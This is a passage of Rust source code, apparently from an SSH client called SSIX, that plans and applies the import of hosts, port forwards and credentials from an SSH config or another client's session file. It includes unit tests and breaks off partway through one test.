pub(crate) fn forward_refusal(args: &[String], why: String) -> Refusal {
    if args.iter().any(|arg| is_unix_socket(arg)) {
        Refusal::unsupported(why)
    } else {
        Refusal::invalid(why)
    }
}

/// What a config's bind address means for a local or dynamic forward.
pub(crate) enum LocalBind {
    /// Loopback, which is where a forward listens with no address at all.
    Default,
    /// An IP to keep, and whether other machines may be able to reach it.
    Address(String, bool),
    /// A name, which SSIX does not take: see `forwards::listen_addr`.
    NotAnAddress,
}

/// `*` means every interface, as it does for `ssh`.
/// Loopback, in either family, or IPv4's loopback written as IPv6
/// (`::ffff:127.0.0.1`). Mirrors `isLoopbackAddress` in `src/lib/bindAddress.ts`.
fn reaches_only_this_machine(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(v4) => v4.is_loopback(),
        IpAddr::V6(v6) => {
            v6.is_loopback() || v6.to_ipv4_mapped().is_some_and(|v4| v4.is_loopback())
        }
    }
}

pub(crate) fn local_bind_address(bind: &str) -> LocalBind {
    if bind == "localhost" {
        return LocalBind::Default;
    }
    let text = if bind == "*" { "0.0.0.0" } else { bind };
    match text.parse::<IpAddr>() {
        Ok(ip) if ip == IpAddr::V4(Ipv4Addr::LOCALHOST) => LocalBind::Default,
        Ok(ip) => LocalBind::Address(ip.to_string(), !reaches_only_this_machine(ip)),
        Err(_) => LocalBind::NotAnAddress,
    }
}

/// One forward directive of a host, as its own connection. `behind_jump` is
/// whether the host goes through a `ProxyJump`: a forward's SSH server is
/// its first hop, so that cannot be expressed.
pub(crate) fn forward_connection(
    alias: &str,
    value: &Value,
    flavor: ForwardFlavor,
    server: &ServerPlan,
    route: &Route,
) -> Result<PlannedConnection, Refusal> {
    if matches!(route, Route::Jump(_)) {
        return Err(Refusal::unsupported(format!(
            "{} on {} goes through a ProxyJump, and SSIX forwards only from a host it reaches directly",
            value.keyword, value.at
        )));
    }
    let args = value
        .args
        .as_ref()
        .map_err(|why| Refusal::invalid(why.clone()))?;
    let located = |why: String| format!("{} on {}: {why}", value.keyword, value.at);

    let listen_arg = args.first().map(String::as_str).unwrap_or_default();
    let destination_arg = match flavor {
        ForwardFlavor::Dynamic => {
            if args.len() != 1 {
                return Err(Refusal::invalid(located(
                    "it takes [address:]port".to_string(),
                )));
            }
            None
        }
        ForwardFlavor::Remote if args.len() == 1 => {
            return Err(Refusal::unsupported(located(
                "no destination makes this a reverse SOCKS proxy, which SSIX cannot set up"
                    .to_string(),
            )));
        }
        ForwardFlavor::Local | ForwardFlavor::Remote => {
            if args.len() != 2 {
                return Err(Refusal::invalid(located(
                    "it takes [address:]port and host:port".to_string(),
                )));
            }
            Some(args[1].as_str())
        }
    };

    let listen =
        parse_forward_end(listen_arg).map_err(|why| forward_refusal(args, located(why)))?;
    let destination = destination_arg
        .map(|arg| {
            let end = parse_forward_end(arg).map_err(|why| forward_refusal(args, located(why)))?;
            match end.host {
                Some(host) if valid_host(&host) => Ok((host, end.port)),
                _ => Err(Refusal::invalid(located(format!(
                    "'{arg}' does not name a host and port"
                )))),
            }
        })
        .transpose()?;

    let mut notes = server.notes.clone();
    let mut bind_address = None;
    let mut open_bind = false;
    if listen.host.is_none() && listen_arg.starts_with(':') && flavor != ForwardFlavor::Remote {
        notes.push(
            "The empty bind address is dropped: ssh would listen on every network, this listens on 127.0.0.1"
                .to_string(),
        );
    }
    if let Some(bind) = &listen.host {
        match (flavor, local_bind_address(bind)) {
            (ForwardFlavor::Remote, _) => notes.push(format!(
                "The bind address {bind} is dropped: the SSH server chooses where it listens"
            )),
            (_, LocalBind::Default) => {}
            (_, LocalBind::Address(address, open)) => {
                if open {
                    notes.push(format!(
                        "Listens on {address}, as the config says: anyone who can reach this computer there can use it with no password, so this row starts unticked"
                    ));
                }
                open_bind = open;
                bind_address = Some(address);
            }
            (_, LocalBind::NotAnAddress) => notes.push(format!(
                "The bind address {bind} is dropped: SSIX takes an IP address only, so this listens on 127.0.0.1"
            )),
        }
    }
    let listen_text = listen_addr(bind_address.as_deref(), listen.port)
        .map_err(|why| Refusal::invalid(located(why)))?;

    let gateway_host = server.host.clone();
    let gateway_port = server.port;
    let gateway_credential_id = String::new();
    let (flag, kind, summary) = match (flavor, destination) {
        (ForwardFlavor::Local, Some((destination_host, destination_port))) => (
            "-L",
            ConnectionKind::PortForward {
                gateway_host,
                gateway_port,
                gateway_credential_id,
                bind_address,
                local_port: listen.port,
                destination_host: destination_host.clone(),
                destination_port,
            },
            format!("{listen_text} → {destination_host}:{destination_port}"),
        ),
        (ForwardFlavor::Remote, Some((destination_host, destination_port))) => (
            "-R",
            ConnectionKind::RemoteForward {
                gateway_host,
                gateway_port,
                gateway_credential_id,
                remote_port: listen.port,
                destination_host: destination_host.clone(),
                destination_port,
            },
            format!(
                "remote port {} → {destination_host}:{destination_port}",
                listen.port
            ),
        ),
        _ => (
            "-D",
            ConnectionKind::DynamicForward {
                gateway_host,
                gateway_port,
                gateway_credential_id,
                bind_address,
                local_port: listen.port,
            },
            format!("{listen_text} (SOCKS)"),
        ),
    };
    // The same fields a form-made forward has: its far end when it has one,
    // otherwise its SSH server (`mirroredEndpoint` in the connection form).
    let (host, port) = match &kind {
        ConnectionKind::PortForward {
            destination_host,
            destination_port,
            ..
        }
        | ConnectionKind::RemoteForward {
            destination_host,
            destination_port,
            ..
        } => (destination_host.clone(), *destination_port),
        _ => (server.host.clone(), server.port),
    };
    Ok(PlannedConnection {
        name: format!("{alias} ({flag} {})", listen.port),
        source: value.at.clone(),
        host,
        port,
        kind,
        target_credential: None,
        gateway_credential: Some(server.credential.clone()),
        proxy_command: match route {
            Route::Command(command) => Some(command.clone()),
            Route::Direct | Route::Jump(_) => None,
        },
        host_key_alias: server.host_key_alias.clone(),
        open_bind,
        summary: format!("{summary} on {}", server.address()),
        notes,
        folder: None,
        tags: Vec::new(),
        login_command: None,
    })
}

/// Everything one literal `Host` name asks for: the host itself and one
/// connection per forward.
pub(crate) fn plan_alias(
    config: &ParsedConfig,
    env: &ImportEnv,
    alias: &str,
    at: &Source,
    plan: &mut Plan,
) -> Vec<Result<PlannedConnection, ImportSkip>> {
    if alias.chars().count() > MAX_NAME_CHARS {
        let shown: String = alias.chars().take(40).collect();
        let refusal = Refusal::invalid(format!(
            "The name is longer than {MAX_NAME_CHARS} characters"
        ));
        return vec![Err(refusal.skip(&format!("{shown}…"), at))];
    }
    if hides_text(alias) {
        let refusal = Refusal::invalid("The name holds control or text-direction characters");
        return vec![Err(refusal.skip(alias, at))];
    }
    let resolved = config.resolve(alias);
    if !resolved.named {
        let refusal = Refusal::unsupported(
            "No Host block applies to it: it is negated, or in an Include inside another host's block",
        );
        return vec![Err(refusal.skip(alias, at))];
    }
    let planned = server_plan(env, alias, &resolved, None, None).and_then(|server| {
        let route = route(env, config, alias, &resolved, &server)?;
        Ok((server, route))
    });
    let (server, route) = match planned {
        Ok(planned) => planned,
        Err(refusal) => return vec![Err(refusal.skip(alias, at))],
    };
    if let Some(first) = &resolved.forwards_left_out {
        plan.report_limit(
            format!("Forwards after the first {MAX_FORWARDS_PER_HOST} of a host were not read"),
            first,
        );
    }

    let mut planned = vec![Ok(main_connection(alias, at, &server, &route))];
    for (values, flavor) in [
        (&resolved.local_forwards, ForwardFlavor::Local),
        (&resolved.remote_forwards, ForwardFlavor::Remote),
        (&resolved.dynamic_forwards, ForwardFlavor::Dynamic),
    ] {
        for value in values {
            planned.push(
                forward_connection(alias, value, flavor, &server, &route).map_err(|refusal| {
                    refusal.skip(&format!("{alias} ({})", value.keyword), &value.at)
                }),
            );
        }
    }
    planned
}

/// The kind's serde tag, which is what the frontend calls it.
pub(crate) fn kind_name(kind: &ConnectionKind) -> String {
    let kind = serde_json::to_value(kind).unwrap_or(Json::Null);
    kind["type"].as_str().unwrap_or_default().to_string()
}

/// A planned connection the user can pick.
pub(crate) struct PlanItem {
    planned: PlannedConnection,
    key: String,
    credentials: Vec<ImportCredentialPlan>,
    preselected: bool,
}

#[derive(Default)]
pub(crate) struct Plan {
    items: Vec<PlanItem>,
    skipped: Vec<ImportSkip>,
    notices: Vec<ImportNotice>,
    /// The name each new credential asks for, to tell the rows that would
    /// have to number theirs if an earlier row is ticked too.
    new_credentials: HashMap<String, CredentialSpec>,
    /// Limits reported so far: each one is reported once, however often it is hit.
    limits_reported: HashSet<String>,
    /// Skips past `MAX_SKIPS`, which are counted and not listed.
    skips_left_out: usize,
}

/// Connections the plan must not repeat: those stored, and those it has
/// admitted so far. Indexed because a large config compares every host
/// against all of them.
#[derive(Default)]
pub(crate) struct KnownConnections {
    /// Trimmed name to its destination, and whether it is stored.
    by_name: HashMap<String, (String, bool)>,
    /// Destination to the first name that has it, and whether that is stored.
    by_destination: HashMap<String, (String, bool)>,
    /// Why a name an earlier row took is refused, when not in an SSH config's words.
    duplicate: Option<&'static str>,
}

impl KnownConnections {
    fn of(data: &AppData, home: &Path) -> Self {
        let mut known = Self::default();
        for connection in &data.connections {
            let destination = connection_signature(connection, &data.credentials, home).to_string();
            known.add(connection.name.trim(), destination, true);
        }
        known
    }

    fn add(&mut self, name: &str, destination: String, stored: bool) {
        self.by_destination
            .entry(destination.clone())
            .or_insert_with(|| (name.to_string(), stored));
        self.by_name
            .entry(name.to_string())
            .or_insert((destination, stored));
    }

    /// Why a connection with this name and destination must not be offered.
    fn refusal(&self, name: &str, destination: &str) -> Option<Refusal> {
        let refuse = |category, reason: String| Some(Refusal { category, reason });
        if let Some((known, stored)) = self.by_name.get(name) {
            return match (*stored, known == destination) {
                (true, true) => refuse(
                    ImportSkipCategory::AlreadyImported,
                    "Already in SSIX".to_string(),
                ),
                (true, false) => refuse(
                    ImportSkipCategory::NameClash,
                    format!(
                        "A connection named '{name}' already exists with another destination or key. It stays as it is; rename it or the Host to import this one"
                    ),
                ),
                (false, _) => refuse(
                    ImportSkipCategory::Duplicate,
                    self.duplicate
                        .unwrap_or("An earlier entry in this config uses the same name")
                        .to_string(),
                ),
            };
        }
        match self.by_destination.get(destination) {
            Some((twin, true)) => refuse(
                ImportSkipCategory::AlreadyImported,
                format!("Already in SSIX as '{twin}'"),
            ),
            _ => None,
        }
    }

    /// The earlier row of this plan with the same destination, if any.
    fn twin(&self, destination: &str) -> Option<&str> {
        match self.by_destination.get(destination) {
            Some((twin, false)) => Some(twin),
            _ => None,
        }
    }
}

/// Run `planned` through the checks a real save runs, on its own: whether
/// another row is ticked must not decide whether this one can be. `scratch`
/// comes back as it was.
pub(crate) fn check_row(
    planned: &PlannedConnection,
    scratch: &mut AppData,
    book: &CredentialBook,
) -> Result<(), String> {
    fn stage(
        spec: &Option<CredentialSpec>,
        scratch: &mut AppData,
        book: &CredentialBook,
    ) -> Result<Option<String>, String> {
        let Some(spec) = spec else {
            return Ok(None);
        };
        if let Some((id, _)) = book.shareable.get(spec) {
            return Ok(Some(id.clone()));
        }
        let credential = book.draft(spec)?;
        let id = credential.id.clone();
        scratch.credentials.push(credential);
        Ok(Some(id))
    }

    let before = scratch.credentials.len();
    let checked = stage(&planned.gateway_credential, scratch, book).and_then(|gateway_id| {
        let target_id = stage(&planned.target_credential, scratch, book)?;
        let mut fields = planned.fields(target_id, gateway_id);
        check_connection(scratch, &mut fields, None)
    });
    scratch.credentials.truncate(before);
    checked
}

impl Plan {
    fn skip(&mut self, skip: ImportSkip) {
        if self.skipped.len() < MAX_SKIPS {
            self.skipped.push(skip);
        } else {
            self.skips_left_out += 1;
        }
    }

    fn report_limit(&mut self, message: String, at: &Source) {
        if self.limits_reported.insert(message.clone()) {
            self.notices.push(ImportNotice {
                message,
                source: at.to_string(),
            });
        }
    }

    fn report_row_limit(&mut self, at: &Source) {
        self.report_limit(
            format!("Only the first {MAX_ROWS} connections are offered: the rest of the config was not planned"),
            at,
        );
    }

    /// Offer `planned` as a row, or say why not. `scratch` is the stored data,
    /// and `book` its credentials: a row's name and validity are worked out
    /// against those alone, because the other rows may end up unticked.
    fn admit(
        &mut self,
        mut planned: PlannedConnection,
        scratch: &mut AppData,
        book: &CredentialBook,
        known: &mut KnownConnections,
    ) {
        let destination = planned.signature().to_string();
        // Trimmed as the save will: " web" is stored as "web".
        if let Some(refusal) = known.refusal(planned.name.trim(), &destination) {
            self.skip(refusal.skip(&planned.name, &planned.source));
            return;
        }
        if self.items.len() >= MAX_ROWS {
            self.report_row_limit(&planned.source);
            return;
        }
        if let Err(reason) = check_row(&planned, scratch, book) {
            self.skip(Refusal::invalid(reason).skip(&planned.name, &planned.source));
            return;
        }

        let mut credentials = Vec::new();
        let mut notes = Vec::new();
        for (spec, role) in planned.credentials_by_role() {
            let name = book.name_for(spec);
            let exists = book.shareable.contains_key(spec);
            if !exists && spec.password.is_none() {
                let first = self
                    .new_credentials
                    .entry(name.clone())
                    .or_insert_with(|| spec.clone());
                if first != spec {
                    notes.push(format!(
                        "If a host above with another key named {name} is ticked too, this credential's name gets a number"
                    ));
                }
            }
            credentials.push(ImportCredentialPlan {
                role: role.to_string(),
                name,
                username: spec.username.clone(),
                private_key_path: spec.key_path.clone(),
                password: spec.password.is_some(),
                exists,
            });
        }
        planned.notes.extend(notes);

        let twin = known.twin(&destination).map(str::to_string);
        if let Some(twin) = &twin {
            planned.notes.push(format!(
                "Same destination as '{twin}', so it starts unticked. Tick it to have this name instead, or as well"
            ));
        }
        if planned.proxy_command.is_some() {
            planned.notes.push(PROXY_COMMAND_NOTE.to_string());
        }
        if planned.login_command.is_some() {
            planned.notes.push(LOGIN_COMMAND_NOTE.to_string());
        }
        let network_key = credentials
            .iter()
            .any(|c| c.private_key_path.as_deref().is_some_and(on_network));
        if network_key {
            planned.notes.push(NETWORK_KEY_NOTE.to_string());
        }
        known.add(planned.name.trim(), destination, false);
        // A copied config must not run a command, open a port or reach a share on the default.
        let preselected = twin.is_none()
            && planned.proxy_command.is_none()
            && planned.login_command.is_none()
            && !planned.open_bind
            && !network_key;
        self.items.push(PlanItem {
            key: planned.key(),
            planned,
            credentials,
            preselected,
        });
    }

    fn into_preview(
        self,
        files: Vec<String>,
        read_notices: Vec<ImportNotice>,
        path: String,
        password_import: bool,
    ) -> ImportPreview {
        let skips_left_out = (self.skips_left_out > 0).then(|| ImportNotice {
            message: format!(
                "{} more skipped entries are not listed: only the first {MAX_SKIPS} are",
                self.skips_left_out
            ),
            source: path.clone(),
        });
        let notices = read_notices
            .into_iter()
            .chain(self.notices)
            .chain(skips_left_out)
            .collect();
        ImportPreview {
            path,
            files,
            password_import,
            items: self
                .items
                .into_iter()
                .map(|item| ImportItem {
                    key: item.key,
                    kind: kind_name(&item.planned.kind),
                    source: item.planned.source.to_string(),
                    name: item.planned.name,
                    target: item.planned.summary,
                    credentials: item.credentials,
                    proxy_command: item.planned.proxy_command,
                    login_command: item.planned.login_command,
                    notes: item.planned.notes,
                    preselected: item.preselected,
                })
                .collect(),
            skipped: self.skipped,
            notices,
        }
    }
}

/// Decide what importing `config` over `data` would do. Pure: nothing here
/// depends on which rows the user will tick, and every check runs on a copy.
pub(crate) fn build_plan(config: &ParsedConfig, data: &AppData, env: &ImportEnv) -> Plan {
    let mut planner = Planner::new(data, env);
    let mut hosts = 0;
    for entry in config.host_entries() {
        match entry {
            HostEntry::Pattern { pattern, at } => {
                let reason = if pattern == "*" {
                    "Supplies defaults for the hosts above and below it, not a host of its own"
                } else {
                    "A pattern, not a single host: it supplies options to the hosts it matches"
                };
                planner.plan.skip(ImportSkip {
                    name: pattern,
                    category: ImportSkipCategory::Pattern,
                    reason: reason.to_string(),
                    source: at.to_string(),
                });
            }
            HostEntry::Alias { name, at } => {
                if hosts >= MAX_HOSTS || config.resolve_steps() >= MAX_RESOLVE_STEPS {
                    let message = format!("Hosts after the first {hosts} were not read");
                    planner.plan.report_limit(message, &at);
                    continue;
                }
                if planner.plan.items.len() >= MAX_ROWS {
                    planner.plan.report_row_limit(&at);
                    continue;
                }
                hosts += 1;
                for outcome in plan_alias(config, env, &name, &at, &mut planner.plan) {
                    planner.offer(outcome);
                }
            }
        }
    }
    let mut plan = planner.plan;
    if config.unapplied {
        for item in &mut plan.items {
            item.preselected = false;
            item.planned.notes.push(UNAPPLIED_NOTE.to_string());
        }
    }
    plan
}

/// What the rows are worked out against: the stored data, and the rows so far.
struct Planner {
    plan: Plan,
    scratch: AppData,
    book: CredentialBook,
    known: KnownConnections,
}

impl Planner {
    fn new(data: &AppData, env: &ImportEnv) -> Self {
        Self {
            plan: Plan::default(),
            scratch: data.clone(),
            book: CredentialBook::of(&data.credentials, &env.home),
            known: KnownConnections::of(data, &env.home),
        }
    }

    fn offer(&mut self, outcome: Result<PlannedConnection, ImportSkip>) {
        match outcome {
            Ok(planned) => self
                .plan
                .admit(planned, &mut self.scratch, &self.book, &mut self.known),
            Err(skip) => self.plan.skip(skip),
        }
    }
}

/// `build_plan` for another client's sessions.
pub(crate) fn build_session_plan(read: &SessionFile, data: &AppData, env: &ImportEnv) -> Plan {
    let mut planner = Planner::new(data, env);
    planner.known.duplicate = Some(SESSION_DUPLICATE);
    // The folder of the first session of each name, to tell `Prod/web` from `Staging/web`.
    let mut first_folder: HashMap<String, Option<String>> = HashMap::new();
    let mut sessions = 0;
    for entry in &read.sessions {
        let session = match entry {
            Ok(session) => session,
            Err(skip) => {
                planner.plan.skip(skip.clone());
                continue;
            }
        };
        if sessions >= MAX_HOSTS {
            let message = format!("Sessions after the first {MAX_HOSTS} were not read");
            planner.plan.report_limit(message, &session.source);
            break;
        }
        if planner.plan.items.len() >= MAX_ROWS {
            planner.plan.report_row_limit(&session.source);
            break;
        }
        sessions += 1;
        let (name, folder) = name_and_folder(session);
        let renamed;
        let session = match in_other_folder(&first_folder, &name, &folder) {
            Some(name) => {
                renamed = Session {
                    name,
                    ..session.clone()
                };
                &renamed
            }
            None => session,
        };
        let outcomes = plan_session(env, session);
        // Only a session that could be planned holds its name for those after it.
        if outcomes.first().is_some_and(Result::is_ok) {
            first_folder.entry(name).or_insert(folder);
        }
        for outcome in outcomes {
            planner.offer(outcome);
        }
    }
    planner.plan
}

const SESSION_DUPLICATE: &str =
    "Another session in this file has this name: rename one to import both";

/// A session's name and folder as compared: tabs as spaces, trimmed.
fn name_and_folder(session: &Session) -> (String, Option<String>) {
    let clean = |text: &str| text.replace('\t', " ").trim().to_string();
    (clean(&session.name), session.folder.as_deref().map(clean))
}

/// `web (Staging)` for a session named as an earlier one of another folder,
/// after its own folder's last part. The same on every import of the file, so
/// a second one finds it already imported.
fn in_other_folder(
    first_folder: &HashMap<String, Option<String>>,
    name: &str,
    folder: &Option<String>,
) -> Option<String> {
    if first_folder.get(name).is_none_or(|first| first == folder) {
        return None;
    }
    let last = folder.as_deref()?.rsplit('/').next()?.trim();
    (!last.is_empty()).then(|| format!("{name} ({last})"))
}

/// What an import read: an SSH config, or another client's sessions.
pub(crate) enum Read {
    SshConfig(ParsedConfig),
    Sessions(SessionFile),
}

impl Read {
    fn plan(&self, data: &AppData, env: &ImportEnv) -> Plan {
        match self {
            Read::SshConfig(config) => build_plan(config, data, env),
            Read::Sessions(read) => build_session_plan(read, data, env),
        }
    }
}

/// What the preview asks for: a file of a source, and whether to take its passwords.
#[derive(Debug, Default, Clone)]
pub(crate) struct ImportRequest<'a> {
    pub(crate) path: Option<&'a str>,
    pub(crate) source: ImportSource,
    pub(crate) import_passwords: bool,
}

/// The file, what it says, how to name it, and the environment for it.
pub(crate) fn read_source(
    request: &ImportRequest,
    env: &ImportEnv,
) -> Result<(Read, String, ImportEnv), String> {
    if request.source == ImportSource::SshConfig {
        let path = config_path(request.path, &env.home)?;
        let config = ParsedConfig::read(&path, &env.home)?;
        return Ok((
            Read::SshConfig(config),
            display_path(&path, &env.home),
            env.for_file(&path),
        ));
    }
    let (read, shown) = sources::read(request, &env.home)?;
    Ok((Read::Sessions(read), shown, env.clone()))
}

pub(crate) fn default_path_sync(source: ImportSource, env: &ImportEnv) -> Option<String> {
    sources::default_path(source, &env.home)
}

pub(crate) fn preview_sync(
    request: &ImportRequest,
    env: &ImportEnv,
) -> Result<ImportPreview, String> {
    let (read, shown, env) = read_source(request, env)?;
    let data = load_data()?;
    let plan = read.plan(&data, &env);
    Ok(match read {
        Read::SshConfig(config) => {
            let notices = config
                .notices
                .iter()
                .map(|notice| ImportNotice {
                    message: notice.message.clone(),
                    source: notice.source.to_string(),
                })
                .collect();
            plan.into_preview(config.files.clone(), notices, shown, false)
        }
        Read::Sessions(read) => {
            plan.into_preview(read.files, read.notices, shown, read.password_import)
        }
    })
}

/// Store `items` in `data`, or say why one cannot be. The caller's transaction
/// is what keeps the rows before a refused one from being saved; the passwords
/// go to the secrets store in one write once every row is stored, and the ids
/// returned are what the undo takes back if `data` is not saved.
pub(crate) fn store_items<'a>(
    data: &mut AppData,
    items: impl Iterator<Item = &'a PlanItem>,
    home: &Path,
) -> Result<(ImportResult, Vec<String>), String> {
    // Names come from what is really stored, in the order of the rows
    // ticked: a row left unticked reserves nothing.
    let mut book = CredentialBook::of(&data.credentials, home);
    let result = store_each(data, items, &mut book)?;
    if !book.passwords.is_empty() {
        let passwords: Vec<(&str, &CredentialSecrets)> = book
            .passwords
            .iter()
            .map(|(id, secrets)| (id.as_str(), secrets))
            .collect();
        keychain::replace_for_credentials(&passwords)?;
    }
    Ok((
        result,
        book.passwords.into_iter().map(|(id, _)| id).collect(),
    ))
}

fn forget_secrets(ids: &[String]) {
    let ids: Vec<&str> = ids.iter().map(String::as_str).collect();
    keychain::delete_all_for_credentials(&ids);
}

fn store_each<'a>(
    data: &mut AppData,
    items: impl Iterator<Item = &'a PlanItem>,
    book: &mut CredentialBook,
) -> Result<ImportResult, String> {
    let mut result = ImportResult::default();
    for item in items {
        let credentials_before = data.credentials.len();
        let mut store =
            |spec: &Option<CredentialSpec>| spec.as_ref().map(|s| book.store(data, s)).transpose();
        let gateway_id = store(&item.planned.gateway_credential)?;
        let target_id = store(&item.planned.target_credential)?;
        let mut fields = item.planned.fields(target_id, gateway_id);
        check_connection(data, &mut fields, None)?;
        result
            .connections
            .push(insert_new_connection(data, fields).name);
        // A password of the connection's own is no credential the user sees.
        result.credentials.extend(
            data.credentials[credentials_before..]
                .iter()
                .filter(|credential| !credential.is_private)
                .map(|credential| credential.name.clone()),
        );
    }
    Ok(result)
}

pub(crate) fn apply_sync(
    input: &ImportApplyInput,
    env: &ImportEnv,
) -> Result<ImportResult, String> {
    if input.keys.is_empty() {
        return Err("Choose at least one host to import".to_string());
    }
    // Read before taking the data lock: an include may be slow to open.
    let request = ImportRequest {
        path: input.path.as_deref(),
        source: input.source,
        import_passwords: input.import_passwords,
    };
    let (read, _, env) = read_source(&request, env)?;
    let selected: HashSet<&str> = input.keys.iter().map(String::as_str).collect();
    // One transaction: anything refused below saves nothing at all.
    with_data_mut_undoable(|data| {
        let plan = read.plan(data, &env);
        let planned: HashSet<&str> = plan.items.iter().map(|item| item.key.as_str()).collect();
        if !selected.is_subset(&planned) {
            return Err(STALE_PREVIEW.to_string());
        }
        let (result, written) = store_items(
            data,
            plan.items
                .iter()
                .filter(|item| selected.contains(item.key.as_str())),
            &env.home,
        )?;
        Ok((result, move || forget_secrets(&written)))
    })
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::ssh_config::test_support::TempHome;
    use crate::storage::with_data_mut;

    #[test]
    fn a_loopback_bind_address_is_not_open_to_the_network_in_either_spelling() {
        let open = |bind: &str| match local_bind_address(bind) {
            LocalBind::Address(_, open) => open,
            LocalBind::Default => false,
            LocalBind::NotAnAddress => panic!("{bind} is an address"),
        };
        for closed in [
            "127.0.0.1",
            "127.0.0.2",
            "::1",
            "::ffff:127.0.0.1",
            "::ffff:127.9.8.7",
        ] {
            assert!(!open(closed), "{closed}");
        }
        for reachable in [
            "0.0.0.0",
            "*",
            "::",
            "10.0.0.5",
            "::ffff:10.0.0.5",
            "::ffff:0.0.0.0",
        ] {
            assert!(open(reachable), "{reachable}");
        }
    }

    use crate::storage::test_support::with_isolated_data_dir;

    struct Fixture {
        home: TempHome,
        env: ImportEnv,
    }

    impl Fixture {
        fn new() -> Self {
            let home = TempHome::new();
            // Another file than the one written below: most tests are about
            // any config file, and `live` makes one the file connecting reads.
            let env = ImportEnv {
                home: home.0.clone(),
                local_user: Some("localme".to_string()),
                live_config: home.0.join("not-the-imported-file"),
                store_alias: false,
            };
            Self { home, env }
        }

        /// The file the fixture writes is the one connecting reads.
        fn live() -> Self {
            let mut fixture = Self::new();
            fixture.env.live_config = fixture.home.0.join(".ssh/config");
            fixture
        }

        fn write_config(&self, text: &str) -> String {
            let path = self.home.write(".ssh/config", text);
            path.to_string_lossy().into_owned()
        }

        fn preview(&self, text: &str) -> ImportPreview {
            let path = self.write_config(text);
            preview_sync(
                &ImportRequest {
                    path: Some(&path),
                    ..ImportRequest::default()
                },
                &self.env,
            )
            .unwrap()
        }

        fn apply_all(&self, preview: &ImportPreview) -> ImportResult {
            let keys = preview.items.iter().map(|i| i.key.clone()).collect();
            self.apply(keys).unwrap()
        }

        fn apply(&self, keys: Vec<String>) -> Result<ImportResult, String> {
            let path = self
                .home
                .0
                .join(".ssh/config")
                .to_string_lossy()
                .into_owned();
            apply_sync(
                &ImportApplyInput {
                    path: Some(path),
                    keys,
                    ..ImportApplyInput::default()
                },
                &self.env,
            )
        }

        fn import(&self, text: &str) -> ImportResult {
            let preview = self.preview(text);
            self.apply_all(&preview)
        }

        fn key_path(&self, relative: &str) -> String {
            self.home.0.join(relative).to_string_lossy().into_owned()
        }
    }

    fn in_data_dir(test: impl FnOnce(Fixture)) {
        with_isolated_data_dir(|| test(Fixture::new()));
    }

    fn item<'a>(preview: &'a ImportPreview, name: &str) -> &'a ImportItem {
        preview
            .items
            .iter()
            .find(|i| i.name == name)
            .unwrap_or_else(|| panic!("no item {name}: {preview:#?}"))
    }

    fn skip<'a>(preview: &'a ImportPreview, name: &str) -> &'a ImportSkip {
        preview
            .skipped
            .iter()
            .find(|s| s.name == name)
            .unwrap_or_else(|| panic!("no skip {name}: {preview:#?}"))
    }

    fn names(preview: &ImportPreview) -> Vec<&str> {
        preview.items.iter().map(|i| i.name.as_str()).collect()
    }

    fn stored(name: &str) -> Connection {
        load_data()
            .unwrap()
            .connections
            .into_iter()
            .find(|c| c.name == name)
            .unwrap_or_else(|| panic!("no connection {name}"))
    }

    fn credential_of(id: &str) -> Credential {
        load_data()
            .unwrap()
            .credentials
            .into_iter()
            .find(|c| c.id == id)
            .unwrap_or_else(|| panic!("no credential {id}"))
    }

    const BASIC: &str =
        "Host web\n  HostName 10.0.0.1\n  Port 2200\n  User deploy\n  IdentityFile ~/.ssh/id_web\n";

    #[test]
    #[cfg(unix)]
    fn config_path_defaults_and_expands() {
        let home = Path::new("/home/u");
        assert_eq!(
            config_path(None, home).unwrap(),
            PathBuf::from("/home/u/.ssh/config")
        );
        assert_eq!(
            config_path(Some("  "), home).unwrap(),
            PathBuf::from("/home/u/.ssh/config")
        );
        assert_eq!(
            config_path(Some("~/work/config"), home).unwrap(),
            PathBuf::from("/home/u/work/config")
        );
        assert_eq!(
            config_path(Some("/etc/ssh/ssh_config"), home).unwrap(),
            PathBuf::from("/etc/ssh/ssh_config")
        );
        assert!(config_path(Some("relative/config"), home).is_err());
        assert!(config_path(Some("~other/config"), home).is_err());
    }

    #[test]
    fn a_missing_config_is_a_clear_error() {
        in_data_dir(|f| {
            let error = preview_sync(&ImportRequest::default(), &f.env).unwrap_err();
            assert!(error.contains("~/.ssh/config does not exist"), "{error}");
        });
    }

    #[test]
    fn preview_writes_nothing() {
        in_data_dir(|f| {
            let preview = f.preview(BASIC);
            assert_eq!(names(&preview), ["web"]);
            assert!(!crate::storage::get_data_path().exists());
            assert!(!crate::storage::keychain::secrets_path().exists());
        });
    }

    #[test]
    fn a_full_host_becomes_a_direct_connection_and_a_path_only_credential() {
        in_data_dir(|f| {
            let preview = f.preview(BASIC);
            let web = item(&preview, "web");
            assert_eq!(web.kind, "direct");
            assert_eq!(web.target, "deploy@10.0.0.1:2200");
            assert_eq!(web.source, "~/.ssh/config:1");
            assert_eq!(web.credentials.len(), 1);
            assert_eq!(web.credentials[0].role, "Credential");
            assert_eq!(web.credentials[0].name, "deploy@id_web");
            assert_eq!(
                web.credentials[0].private_key_path.as_deref(),
                Some(f.key_path(".ssh/id_web").as_str())
            );
            assert!(!web.credentials[0].exists);
            assert!(web.notes.is_empty());

            let result = f.apply_all(&preview);
            assert_eq!(result.connections, ["web"]);
            assert_eq!(result.credentials, ["deploy@id_web"]);

            let connection = stored("web");
            assert_eq!(connection.host, "10.0.0.1");
            assert_eq!(connection.port, 2200);
            assert_eq!(connection.kind, ConnectionKind::Direct);
            let credential = credential_of(connection.credential_id.as_deref().unwrap());
            assert_eq!(credential.username, "deploy");
            assert!(!credential.is_private);
            assert_eq!(
                credential.kind,
                CredentialKind::SshKey {
                    private_key_path: Some(f.key_path(".ssh/id_web")),
                    private_key: None,
                    passphrase: None,
                }
            );
        });
    }

    #[test]
    fn key_contents_are_never_read() {
        in_data_dir(|f| {
            f.home
                .write(".ssh/id_web", "-----BEGIN SENTINEL KEY CONTENTS-----");
            f.import(BASIC);
            let data = std::fs::read_to_string(crate::storage::get_data_path()).unwrap();
            assert!(data.contains("id_web"));
            assert!(!data.contains("SENTINEL"));
            // A path-only credential has nothing to put in the secrets file.
            assert!(!crate::storage::keychain::secrets_path().exists());
        });
    }

    #[test]
    fn host_star_defaults_and_first_value_wins_reach_the_connection() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host web\n  User deploy\nHost db\n  Port 5022\nHost *\n  User shared\n  Port 2200\n  IdentityFile ~/.ssh/shared\n",
            );
            assert_eq!(item(&preview, "web").target, "deploy@web:2200");
            assert_eq!(item(&preview, "db").target, "shared@db:5022");
